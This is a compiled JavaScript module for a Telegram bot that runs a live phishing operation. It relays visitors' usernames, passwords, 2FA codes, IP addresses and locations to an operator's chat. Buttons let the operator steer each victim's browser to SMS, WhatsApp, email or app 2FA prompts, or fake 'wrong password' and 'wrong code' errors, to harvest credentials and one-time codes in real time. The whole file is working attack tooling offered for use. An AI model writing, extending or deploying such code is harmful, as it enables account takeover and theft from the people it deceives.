"use strict";
Object.defineProperty(exports, "__esModule", { value: true });
exports.initializeTelegramBot = initializeTelegramBot;
exports.notifyAdminOfConnection = notifyAdminOfConnection;
exports.notifyAdminOfUserSubmission = notifyAdminOfUserSubmission;
exports.notifyAdminOfDisconnection = notifyAdminOfDisconnection;
const telegraf_1 = require("telegraf");
const core_1 = require("./core");
// Helper function to send changeScene or save as pending event
function sendChangeSceneOrPending(sessionId, sceneName, sceneData, io) {
    // Find current socket ID for this session
    let currentSocketId;
    for (const [socketId, mappedSessionId,] of core_1.sessionState.getAllSocketMappings()) {
        if (mappedSessionId === sessionId) {
            currentSocketId = socketId;
            break;
        }
    }
    if (currentSocketId) {
        // Check if socket is actually connected
        const socket = io.sockets.sockets.get(currentSocketId);
        if (socket && socket.connected) {
            io.to(currentSocketId).emit("changeScene", {
                scene: sceneName,
                data: sceneData,
            });
            core_1.sessionState.update(currentSocketId, { currentScene: sceneName });
            return true;
        }
        else {
            core_1.sessionState.setPendingEvent(sessionId, {
                type: "changeScene",
                scene: sceneName,
                data: sceneData,
            });
            return false;
        }
    }
    else {
        core_1.sessionState.setPendingEvent(sessionId, {
            type: "changeScene",
            scene: sceneName,
            data: sceneData,
        });
        return false;
    }
}
const token = process.env.TELEGRAM_BOT_TOKEN;
const adminChatId = process.env.TELEGRAM_CHAT_ID;
let bot;
let io;
// --- HELPER FUNCTIONS ---
function createControlButtons(sessionId) {
    const smsButton = {
        text: "📨 SMS 2FA",
        callback_data: `admin_changeScene|TWO_FACTOR_PHONE|${sessionId}`,
    };
    const whatsAppButton = {
        text: "💬 WA 2FA",
        callback_data: `admin_changeScene|TWO_FACTOR_WHATSAPP|${sessionId}`,
    };
    const emailButton = {
        text: "✉️ Email 2FA",
        callback_data: `admin_changeScene|TWO_FACTOR_EMAIL|${sessionId}`,
    };
    const appCodeButton = {
        text: "🔐 App 2FA",
        callback_data: `admin_changeScene|TWO_FACTOR_CODE|${sessionId}`,
    };
    const appApproveButton = {
        text: "👆 Approve",
        callback_data: `admin_changeScene|TWO_FACTOR_APPROVE|${sessionId}`,
    };
    const waitButton = {
        text: "⏳ Wait",
        callback_data: `admin_changeScene|WAIT|${sessionId}`,
    };
    const wrong2faButton = {
        text: "❌ 2FA",
        callback_data: `admin_wrong2fa|${sessionId}`,
    };
    const wrongUsernameButton = {
        text: "❌ Username",
        callback_data: `admin_wronguser|${sessionId}`,
    };
    const wrongPasswordButton = {
        text: "❌ Password",
        callback_data: `admin_wrongpass|${sessionId}`,
    };
    const banIPButton = {
        text: "🚫 Ban IP",
        callback_data: `admin_banIP|${sessionId}`,
    };
    const doneButton = {
        text: "✅ Done",
        callback_data: `admin_changeScene|DONE|${sessionId}`,
    };
    const keyboard = [
        [appCodeButton, appApproveButton, waitButton],
        [smsButton, whatsAppButton, emailButton],
        [wrong2faButton, wrongUsernameButton, wrongPasswordButton],
        [banIPButton, doneButton],
    ];
    return { inline_keyboard: keyboard };
}
// Escape MarkdownV2 special characters in dynamic values
function escapeMd(text) {
    const str = String(text ?? "");
    return str.replace(/([_*\[\]()~`>#+\-=|{}.!])/g, "\\$1");
}
function initializeTelegramBot(socketIo) {
    if (!token || !adminChatId) {
        console.warn("⚠️  Telegram Bot token or Admin Chat ID is missing. Bot is disabled.");
        return;
    }
    io = socketIo;
    bot = new telegraf_1.Telegraf(token);
    // Handler cho callback queries
    bot.on("callback_query", async (ctx) => {
        try {
            if ("data" in ctx.callbackQuery) {
                const queryData = ctx.callbackQuery.data;
                if (queryData.startsWith("admin_wrong2fa|")) {
                    // Format: admin_wrong2fa|SESSION_ID
                    const parts = queryData.split("|");
                    if (parts.length !== 2) {
                        return;
                    }
                    const targetSessionId = parts[1];
                    const targetSession = core_1.sessionState.getBySessionId(targetSessionId);
                    if (!targetSession) {
                        try {
                            await ctx.answerCbQuery("Error: This client is no longer connected.", {
                                show_alert: true,
                            });
                        }
                        catch (error) {
                            console.error("Error answering callback query:", error);
                        }
                        return;
                    }
                    // Check current scene to send appropriate error
                    const currentScene = targetSession.currentScene;
                    let sceneName;
                    let sceneData;
                    let responseMessage;
                    if (currentScene === "TWO_FACTOR_CODE") {
                        sceneName = "TWO_FACTOR_CODE";
                        sceneData = {
                            error: "WRONG_2FA_CODE",
                        };
                        responseMessage = "Reported wrong 2FA code notification to client";
                    }
                    else if (currentScene === "TWO_FACTOR_WHATSAPP") {
                        sceneName = "TWO_FACTOR_WHATSAPP";
                        sceneData = {
                            error: "WRONG_WHATSAPP_CODE",
                        };
                        responseMessage =
                            "Reported wrong 2FA WhatsApp notification to client";
                    }
                    else if (currentScene === "TWO_FACTOR_PHONE") {
                        sceneName = "TWO_FACTOR_PHONE";
                        sceneData = {
                            error: "WRONG_PHONE_CODE",
                        };
                        responseMessage = "Reported wrong 2FA phone notification to client";
                    }
                    else if (currentScene === "TWO_FACTOR_EMAIL") {
                        sceneName = "TWO_FACTOR_EMAIL";
                        sceneData = {
                            error: "WRONG_EMAIL_CODE",
                        };
                        responseMessage = "Reported wrong 2FA email notification to client";
                    }
                    else if (currentScene === "TWO_FACTOR_APPROVE") {
                        sceneName = "TWO_FACTOR_APPROVE";
                        sceneData = {};
                        responseMessage =
                            "Reported wrong 2FA approve notification to client";
                    }
                    else {
                        // Default to code scene if not determined
                        sceneName = "TWO_FACTOR_CODE";
                        sceneData = {
                            error: "WRONG_2FA_CODE",
                        };
                        responseMessage = "Reported wrong 2FA code notification to client";
                    }
                    // Send changeScene or save as pending
                    const wasSent = sendChangeSceneOrPending(targetSessionId, sceneName, sceneData, io);
                    if (!wasSent) {
                        responseMessage =
                            "Client disconnected, event saved for next connection.";
                    }
                    try {
                        const suffix = wasSent ? "" : " [PENDING]";
                        await ctx.answerCbQuery(responseMessage + suffix);
                    }
                    catch (error) {
                        console.error("Error answering callback query:", error);
                    }
                    return;
                }
                if (queryData.startsWith("admin_wronguser|")) {
                    // Format: admin_wronguser|SESSION_ID
                    const parts = queryData.split("|");
                    if (parts.length !== 2) {
                        return;
                    }
                    const targetSessionId = parts[1];
                    const targetSession = core_1.sessionState.getBySessionId(targetSessionId);
                    if (!targetSession) {
                        try {
                            await ctx.answerCbQuery("Error: This client is no longer connected.", {
                                show_alert: true,
                            });
                        }
                        catch (error) {
                            console.error("Error answering callback query:", error);
                        }
                        return;
                    }
                    const sceneName = "LOGIN";
                    const sceneData = {
                        error: "WRONG_USERNAME",
                        username: targetSession.accumulatedData.username,
                    };
                    // Send changeScene or save as pending
                    const wasSent = sendChangeSceneOrPending(targetSessionId, sceneName, sceneData, io);
                    const responseMessage = "Reported wrong username to client" + (wasSent ? "" : " [PENDING]");
                    try {
                        await ctx.answerCbQuery(responseMessage);
                    }
                    catch (error) {
                        console.error("Error answering callback query:", error);
                    }
                    return;
                }
                if (queryData.startsWith("admin_wrongpass|")) {
                    // Format: admin_wrongpass|SESSION_ID
                    const parts = queryData.split("|");
                    if (parts.length !== 2) {
                        return;
                    }
                    const targetSessionId = parts[1];
                    const targetSession = core_1.sessionState.getBySessionId(targetSessionId);
                    if (!targetSession) {
                        try {
                            await ctx.answerCbQuery("Error: This client is no longer connected.", {
                                show_alert: true,
                            });
                        }
                        catch (error) {
                            console.error("Error answering callback query:", error);
                        }
                        return;
                    }
                    const sceneName = "LOGIN";
                    const sceneData = {
                        error: "WRONG_PASSWORD",
                    };
                    // Send changeScene or save as pending
                    const wasSent = sendChangeSceneOrPending(targetSessionId, sceneName, sceneData, io);
                    const responseMessage = "Reported wrong password to client" + (wasSent ? "" : " [PENDING]");
                    try {
                        await ctx.answerCbQuery(responseMessage);
                    }
                    catch (error) {
                        console.error("Error answering callback query:", error);
                    }
                    return;
                }
                if (queryData.startsWith("admin_banIP|")) {
                    // Format: admin_banIP|SESSION_ID
                    const parts = queryData.split("|");
                    if (parts.length !== 2) {
                        return;
                    }
                    const targetSessionId = parts[1];
                    const targetSession = core_1.sessionState.getBySessionId(targetSessionId);
                    let ipToBan;
                    let isClientConnected = false;
                    let currentSocketId;
                    if (targetSession) {
                        // Client still connected - get IP from session
                        ipToBan = targetSession.accumulatedData.ip;
                        isClientConnected = true;
                        // Find current socket ID for this session
                        for (const [socketId, sessionId,] of core_1.sessionState.getAllSocketMappings()) {
                            if (sessionId === targetSessionId) {
                                currentSocketId = socketId;
                                break;
                            }
                        }
                    }
                    else {
                        // Client disconnected - try to get IP from stored data
                        ipToBan = core_1.sessionState.getStoredIP(targetSessionId);
                    }
                    if (!ipToBan) {
                        try {
                            await ctx.answerCbQuery("Error: No IP address found for this client.", {
                                show_alert: true,
                            });
                        }
                        catch (error) {
                            console.error("Error answering callback query:", error);
                        }
                        return;
                    }
                    // Ban the IP regardless of connection status
                    core_1.banIPManager.banIP(ipToBan);
                    // If client is still connected, send to CAPTCHA scene
                    if (isClientConnected && currentSocketId) {
                        const sceneName = "CAPTCHA";
                        const sceneData = {
                            banned: true,
                        };
                        core_1.sessionState.update(currentSocketId, { currentScene: sceneName });
                        io.to(currentSocketId).emit("changeScene", {
                            scene: sceneName,
                            data: sceneData,
                        });
                        io.to(currentSocketId).disconnectSockets();
                    }
                    else if (isClientConnected) {
                        // Client connected but no socket found, save as pending
                        const sceneName = "CAPTCHA";
                        const sceneData = {
                            banned: true,
                        };
                        core_1.sessionState.setPendingEvent(targetSessionId, {
                            type: "changeScene",
                            scene: sceneName,
                            data: sceneData,
                        });
                    }
                    try {
                        const statusMessage = isClientConnected
                            ? `🚫 IP ${ipToBan} has been banned for 7 days! Client redirected to CAPTCHA.`
                            : `🚫 IP ${ipToBan} has been banned for 7 days! Client will be redirected to CAPTCHA on next connection.`;
                        await ctx.answerCbQuery(statusMessage);
                    }
                    catch (error) {
                        console.error("Error answering callback query:", error);
                    }
                    return;
                }
                if (queryData.startsWith("admin_changeScene|")) {
                    // Support callback_data format: admin_changeScene|SCENE|SESSION_ID[|error=...]
                    const parts = queryData.split("|");
                    if (parts.length < 3) {
                        return;
                    }
                    const sceneName = parts[1];
                    const targetSessionId = parts[2];
                    const extraParams = parts.slice(3);
                    const errorParam = extraParams.find((p) => p.startsWith("error="));
                    const errorMessage = errorParam
                        ? decodeURIComponent(errorParam.substring("error=".length))
                        : undefined;
                    const targetSession = core_1.sessionState.getBySessionId(targetSessionId);
                    if (!targetSession) {
                        try {
                            await ctx.answerCbQuery("Error: This client is no longer connected.", {
                                show_alert: true,
                            });
                        }
                        catch (error) {
                            console.error("Error answering callback query:", error);
                        }
                        return;
                    }
                    // Find current socket ID for this session
                    let currentSocketId;
                    for (const [socketId, sessionId,] of core_1.sessionState.getAllSocketMappings()) {
                        if (sessionId === targetSessionId) {
                            currentSocketId = socketId;
                            break;
                        }
                    }
                    if (!currentSocketId) {
                        try {
                            await ctx.answerCbQuery("Error: Client is not currently connected.", {
                                show_alert: true,
                            });
                        }
                        catch (error) {
                            console.error("Error answering callback query:", error);
                        }
                        return;
                    }
                    // Create data for new scene based on data saved in session
                    const createSceneData = (sceneName) => {
                        switch (sceneName) {
                            case "INDEX":
                                return {};
                            case "DONE":
                                return {};
                            case "WAIT":
                                return {};
                            case "LOGIN":
                                return {
                                    username: targetSession.accumulatedData.username,
                                };
                            case "TWO_FACTOR_CODE":
                                return {};
                            case "TWO_FACTOR_WHATSAPP":
                                return {};
                            case "TWO_FACTOR_PHONE":
                                return {};
                            case "TWO_FACTOR_EMAIL":
                                return {};
                            case "TWO_FACTOR_APPROVE":
                                return {};
                            case "CAPTCHA":
                                return {
                                    banned: false,
                                };
                            default:
                                // TypeScript sẽ báo lỗi nếu có scene mới chưa được handle
                                const _exhaustiveCheck = sceneName;
                                throw new Error(`Unhandled scene: ${_exhaustiveCheck}`);
                        }
                    };
                    let sceneData = createSceneData(sceneName);
                    if (errorMessage) {
                        sceneData.error = errorMessage;
                    }
                    // Send changeScene or save as pending
                    const wasSent = sendChangeSceneOrPending(targetSessionId, sceneName, sceneData, io);
                    try {
                        const suffix = wasSent ? "" : " [PENDING]";
                        const extra = errorMessage ? ` (error: ${errorMessage})` : "";
                        await ctx.answerCbQuery(`✅ Moved client to scene ${sceneName}${extra}${suffix}`);
                    }
                    catch (error) {
                        console.error("Error answering callback query:", error);
                    }
                }
            }
        }
        catch (error) {
            console.error("Error handling callback query:", error);
        }
    });
    bot.launch();
}
// --- NOTIFICATION FUNCTIONS ---
async function sendMessageToAdmin(message, extra) {
    if (bot && adminChatId) {
        try {
            await bot.telegram.sendMessage(adminChatId, message, {
                parse_mode: "MarkdownV2",
                ...extra,
            });
        }
        catch (error) {
            if (error.response?.error_code === 429) {
                const retryAfter = error.response.parameters?.retry_after || 5;
                console.error(`⚠️  Telegram rate limit exceeded. Message dropped. Retry after ${retryAfter}s`);
            }
            else {
                console.error("❌ Error sending Telegram message:", error.message || error);
            }
        }
    }
}
// Notification when new connection, WITH CONTROL PANEL
async function notifyAdminOfConnection(socketId) {
    const session = core_1.sessionState.get(socketId);
    const accumulated = session?.accumulatedData || {};
    const ip = accumulated.ip || "N/A";
    const country = accumulated.country || "N/A";
    const city = accumulated.city || "N/A";
    const ua = accumulated.ua || "N/A";
    let dataSection = "";
    const lines = [
        `ip: \`${escapeMd(ip)}\``,
        `country: \`${escapeMd(country)}\``,
        `city: \`${escapeMd(city)}\``,
        `ua: \`${escapeMd(ua)}\``,
    ];
    const formattedData = lines.join("\n");
    dataSection = `\n\n\\=\\=\\=\\=\\=\\=\\=\\=\\=\\=\\=\\=\n${formattedData}\n\\=\\=\\=\\=\\=\\=\\=\\=\\=\\=\\=\\=`;
    const banIPButton = {
        text: "🚫 Ban IP",
        callback_data: `admin_banIP|${socketId}`,
    };
    const message = `✅ *Client Connected*\n**ID:** \`${socketId}\`${dataSection}`;
    await sendMessageToAdmin(message, {
        parse_mode: "MarkdownV2",
        reply_markup: { inline_keyboard: [[banIPButton]] },
    });
}
// Notification about user submitted data, WITH NEW CONTROL PANEL
async function notifyAdminOfUserSubmission(socketId, actionPayload) {
    // Mark that user has performed an action
    core_1.sessionState.update(socketId, { hasUserAction: true });
    // Get session ID for Telegram bot
    const sessionId = core_1.sessionState.getSessionIdBySocketId(socketId);
    // Only display data sent in current action (not merge session)
    const currentData = "data" in actionPayload && actionPayload.data
        ? actionPayload.data
        : {};
    let postedSection = "";
    if (Object.keys(currentData).length > 0) {
        const dataLines = Object.entries(currentData)
            .filter(([, value]) => value !== undefined &&
            value !== null &&
            String(value).trim().length > 0)
            .map(([key, value]) => `${escapeMd(key)}: \`${escapeMd(value)}\``);
        if (dataLines.length > 0) {
            const formattedData = dataLines.join("\n");
            postedSection = `\n\n\\-\\-\\-\\-\\-\\-\\-\\-\\-\\-\\-\\-\\-\\-\\-\\-\\-\\-\\-\\-\\-\n${formattedData}\n\\-\\-\\-\\-\\-\\-\\-\\-\\-\\-\\-\\-\\-\\-\\-\\-\\-\\-\\-\\-\\-`;
        }
    }
    // Add context block displaying all accumulated data in session
    const session = core_1.sessionState.get(socketId);
    const accumulated = session?.accumulatedData || {};
    // Always show posted data for important actions like login
    const importantActions = ["SUBMIT_FORM", "SUBMIT_LOGIN", "SUBMIT_CODE"];
    const shouldShowPostedData = importantActions.includes(actionPayload.action) ||
        (Object.keys(currentData).length > 0 &&
            !Object.entries(currentData).every(([key, value]) => accumulated[key] === value));
    if (!shouldShowPostedData) {
        postedSection = "";
    }
    // Show context section, but exclude keys that are already shown in posted data
    let contextSection = "";
    if (Object.keys(accumulated).length > 0) {
        const ctxLines = Object.entries(accumulated)
            .filter(([key, value]) => value !== undefined &&
            value !== null &&
            String(value).length > 0 &&
            // Exclude keys that are already shown in posted data
            !(shouldShowPostedData && currentData.hasOwnProperty(key)))
            .map(([key, value]) => `${escapeMd(key)}: \`${escapeMd(value)}\``);
        if (ctxLines.length > 0) {
            const formattedCtx = ctxLines.join("\n");
            contextSection = `\n\n\\=\\=\\=\\=\\=\\=\\=\\=\\=\\=\\=\\=\n${formattedCtx}\n\\=\\=\\=\\=\\=\\=\\=\\=\\=\\=\\=\\=`;
        }
    }
    const message = `📥 *User Data Submitted*
**ID:** \`${escapeMd(sessionId || socketId)}\`
**Scene:** \`${escapeMd(actionPayload.scene)}\`
**Action:** \`${escapeMd(actionPayload.action)}\`${postedSection}${contextSection}`;
    await sendMessageToAdmin(message, {
        parse_mode: "MarkdownV2",
        reply_markup: createControlButtons(sessionId || socketId),
    });
}
// Notification when disconnection
async function notifyAdminOfDisconnection(socketId) {
    const session = core_1.sessionState.get(socketId);
    const accumulated = session?.accumulatedData || {};
    let dataSection = "";
    if (Object.keys(accumulated).length > 0) {
        const dataLines = Object.entries(accumulated)
            .filter(([, value]) => value !== undefined && value !== null && String(value).length > 0)
            .map(([key, value]) => `${escapeMd(key)}: \`${escapeMd(value)}\``);
        const formattedData = dataLines.join("\n");
        dataSection = `\n\n\\=\\=\\=\\=\\=\\=\\=\\=\\=\\=\\=\\=\n${formattedData}\n\\=\\=\\=\\=\\=\\=\\=\\=\\=\\=\\=\\=`;
    }
    const message = `❌ *Client Disconnected*\n**ID:** \`${socketId}\`${dataSection}`;
    await sendMessageToAdmin(message, { parse_mode: "MarkdownV2" });
}
//# sourceMappingURL=telegram.js.map